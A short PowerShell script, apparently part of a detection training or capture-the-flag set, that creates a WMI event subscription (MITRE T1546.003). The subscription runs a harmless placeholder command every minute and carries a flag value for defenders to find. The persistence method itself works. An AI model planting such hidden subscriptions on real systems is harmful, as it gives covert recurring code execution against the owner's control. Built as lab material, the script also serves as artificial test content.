# V07 - WMI Persistence | MITRE T1546.003
param([ValidateLength(20,20)][string]$Flag = "PLACEHOLDERFLAG00001")

Get-WMIObject -Namespace "root\subscription" -Class __EventFilter -EA SilentlyContinue | Where-Object { $_.Name -eq "TrustTrapFilter" } | ForEach-Object { $_.Delete() }
Get-WMIObject -Namespace "root\subscription" -Class CommandLineEventConsumer -EA SilentlyContinue | Where-Object { $_.Name -eq "TrustTrapConsumer" } | ForEach-Object { $_.Delete() }

$filter = Set-WmiInstance -Namespace "root\subscription" -Class __EventFilter -Arguments @{
    EventNameSpace = "root\cimv2"
    Name           = "TrustTrapFilter"
    Query          = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Seconds = 0"
    QueryLanguage  = "WQL"
}
$consumer = Set-WmiInstance -Namespace "root\subscription" -Class CommandLineEventConsumer -Arguments @{
    Name                = "TrustTrapConsumer"
    CommandLineTemplate = "powershell.exe -NonInteractive -Command `"# FLAG:$Flag; echo Maintenance`""
}
Set-WmiInstance -Namespace "root\subscription" -Class __FilterToConsumerBinding -Arguments @{
    Filter = $filter; Consumer = $consumer
} | Out-Null

Write-Host "[V07] WMI persistence subscription created."
exit 0
